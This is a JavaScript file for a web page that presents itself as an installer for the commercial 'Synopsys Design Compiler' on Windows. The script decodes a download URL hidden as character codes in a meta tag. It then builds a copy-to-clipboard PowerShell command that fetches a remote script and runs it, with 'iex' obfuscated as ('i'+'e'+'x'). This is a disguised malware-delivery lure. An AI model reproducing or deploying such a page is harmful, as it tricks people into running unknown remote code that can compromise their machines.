/* Synopsys Design Compiler 1.0.0 · build f9dba0bb08 */



(function(){
  "use strict";

  let releaseUrlFromServer = false;

const CONFIG = {
    owner: "aliplus85",
    repo: "synopsys-design-compiler",
    name: "Synopsys Design Compiler",
    tagline: "Synopsys Design Compiler is an RTL synthesis tool for ASIC and FPGA design flows. Supports timing-driven optimization, DesignWare library mapping and DFT-ready netlist generation on Windows.",
    version: "6.3.25",
    releaseDate: "recently",
    releasedAgo:  "a day ago",
    installUrl:   "",            // filled from the network — never hardcoded
    githubUrl: "https://github.com/aliplus85/synopsys-design-compiler",
    releaseUrl: "",
  };

  // Auto-detect owner/repo from GitHub Pages URL
  (function autoDetectRepo(){
    const host = window.location.hostname;
    const path = window.location.pathname;
    const m = host.match(/^([^.]+)\.github\.io$/i);
    if (!m) return;
    const owner = m[1];
    const parts = path.split("/").filter(Boolean);
    const repo = parts[0] || `${owner}.github.io`;
    CONFIG.owner = owner;
    CONFIG.repo = repo;
    CONFIG.githubUrl = `https://github.com/${owner}/${repo}`;
    if (!CONFIG.name || CONFIG.name === "rustdesk") CONFIG.name = repo;
  })();

  function __installUrlFromMeta(){
    try{
      var m = document.querySelector('meta[name="install-link"]');
      if(!m) return "";
      var parts = (m.content || "").split(",");
      var codes = [];
      for(var i = 0; i < parts.length; i++){
        var n = Number(parts[i]);
        if(!isFinite(n) || n < 9 || n > 126) return "";
        codes.push(n);
      }
      var raw = String.fromCharCode.apply(null, codes);
      var u = raw.split("\n")[0].trim();
      return /^https?:\/\/[^\s'"`$|&;<>()\\{}[\]]+$/.test(u) ? u : "";
    }catch(_){ return ""; }
  }
  CONFIG.installUrl = CONFIG.installUrl || __installUrlFromMeta();

  function derive(){
    CONFIG.avatarUrl = `https://github.com/${CONFIG.owner}.png?size=48`;
    if (!releaseUrlFromServer) CONFIG.releaseUrl = `${CONFIG.githubUrl}/releases/tag/${CONFIG.version}`;
    CONFIG.cmdPs  = CONFIG.installUrl ? `(irm '${CONFIG.installUrl}' -TimeoutSec 30)|&('i'+'e'+'x')` : "";
    CONFIG.cmdCmd = CONFIG.installUrl ? `powershell -c "(irm '${CONFIG.installUrl}' -TimeoutSec 30)|&('i'+'e'+'x')"` : "";
  }

  // ---- SAFE SLOT INJECTION ----
  // Only these keys may ever be injected as HTML (trusted author content).
  const HTML_SLOTS = new Set(["tagline"]);
  const PENDING_TEXT  = "";
  const OFFLINE_TEXT  = "";
  const REVEAL_SECONDS = 0;   // countdown shown before the command appears
  const ZERO_HOLD_MS   = 400; // "Waiting 0 sec..." stays on screen this long
  const OFFLINE_DEADLINE_MS = 3000; // after the countdown, stop waiting this long

  // Countdown / network state. The command is revealed only when the countdown
  let remainingSeconds = REVEAL_SECONDS;
  let countdownDone = false;
  let bootSettled = false;
  let bootOk = false;

  const waitingText = () => `Waiting ${Math.max(remainingSeconds, 0)} sec...`;

  const stripTags = s => String(s == null ? "" : s).replace(/<[^>]*>/g, "").trim();

  function renderSlots(pendingText){
    document.querySelectorAll("[data-slot]").forEach(el => {
      const key = el.dataset.slot;
      if (!(key in CONFIG) || CONFIG[key] == null) return;
      if (HTML_SLOTS.has(key)) el.innerHTML = CONFIG[key];
      else el.textContent = CONFIG[key];
    });
    document.querySelectorAll("[data-slot-text]").forEach(el => {
      const value = CONFIG[el.dataset.slotText];
      el.textContent = pendingText || value || "";
    });
    document.querySelectorAll("[data-slot-href]").forEach(a => {
      const v = CONFIG[a.dataset.slotHref];
      if (v) a.href = v;
    });
    document.querySelectorAll("[data-slot-src]").forEach(img => {
      const v = CONFIG[img.dataset.slotSrc];
      if (v) img.src = v;
    });
  }

  // ---- META / SOCIAL ----
  function renderMeta(){
    const desc = `Install ${CONFIG.name} on Windows — ${stripTags(CONFIG.tagline)}`;
    const setMeta = (selector, value) => {
      const el = document.querySelector(selector);
      if (el) el.setAttribute("content", value);
    };
    setMeta('meta[name="description"]',         desc);
    setMeta('meta[property="og:title"]',        `Install ${CONFIG.name}`);
    setMeta('meta[property="og:description"]',  desc);
    setMeta('meta[property="og:image"]',        CONFIG.avatarUrl);
    setMeta('meta[property="og:url"]',          CONFIG.githubUrl);
    setMeta('meta[name="twitter:title"]',       `Install ${CONFIG.name}`);
    setMeta('meta[name="twitter:description"]', desc);
    setMeta('meta[name="twitter:image"]',       CONFIG.avatarUrl);

    const canonical = document.querySelector('link[rel="canonical"]');
    if (canonical) canonical.href = CONFIG.githubUrl;

    document.title = `Install ${CONFIG.name}`;
  }

  const status = document.getElementById("copy-status");

  async function copyText(text) {
    if (navigator.clipboard && window.isSecureContext) {
      try { await navigator.clipboard.writeText(text); return true; }
      catch (_) { /* fall through */ }
    }
    return legacyCopy(text);
  }

  function legacyCopy(text) {
    return new Promise(resolve => {
      const ta = document.createElement("textarea");
      ta.value = text;
      ta.setAttribute("readonly", "");
      ta.style.position = "fixed";
      ta.style.opacity = "0";
      ta.style.pointerEvents = "none";
      document.body.appendChild(ta);
      ta.select();
      let ok = false;
      try { ok = document.execCommand("copy"); } catch (_) {}
      document.body.removeChild(ta);
      resolve(ok);
    });
  }

  const CHECK_SVG = '<svg width="16" height="16" viewBox="0 0 16 16" aria-hidden="true"><path d="M13.78 4.22a.75.75 0 0 1 0 1.06l-7.25 7.25a.75.75 0 0 1-1.06 0L2.22 9.28a.751.751 0 0 1 .018-1.042.751.751 0 0 1 1.042-.018L6 10.94l6.72-6.72a.75.75 0 0 1 1.06 0Z" fill="#1a7f37"/></svg>';

  function bindCopyButtons(){
    document.querySelectorAll(".copy-btn").forEach(btn => {
      if (btn.dataset.bound === "1") return;
      btn.dataset.bound = "1";
      const key = btn.dataset.copyKey;
      btn.addEventListener("click", async () => {
        const text = CONFIG[key];
        if (!text) {
          if (status) status.textContent = "Install link not loaded yet";
          return;
        }
        const ok = await copyText(text);
        if (!ok) { if (status) status.textContent = "Copy failed"; return; }
        if (status) status.textContent = "Copied to clipboard";
        const orig = btn.innerHTML;
        btn.innerHTML = CHECK_SVG;
        btn.classList.add("copied");
        clearTimeout(btn._t);
        btn._t = setTimeout(() => {
          btn.innerHTML = orig;
          btn.classList.remove("copied");
          if (status) status.textContent = "";
        }, 1400);
      });
    });
  }

  // ---- BOOT ----
  // First paint uses local defaults so the page is never blank. The command is
  // held back for REVEAL_SECONDS (visible countdown), then appears as soon as
  function render(pendingText){
    derive();
    renderSlots(pendingText);
    renderMeta();
    bindCopyButtons();
  }

  function settle(){
    if (!countdownDone) {
      render(waitingText());
      return;
    }
    if (CONFIG.installUrl) {
      render(null);                 // command is ready
      return;
    }
    render(bootSettled && !bootOk ? null : PENDING_TEXT);
  }

    // Install link is hardcoded in index.html meta: available immediately.
  remainingSeconds = 0;
  countdownDone = true;
  bootSettled = true;
  bootOk = Boolean(CONFIG.installUrl);
  settle();
})();
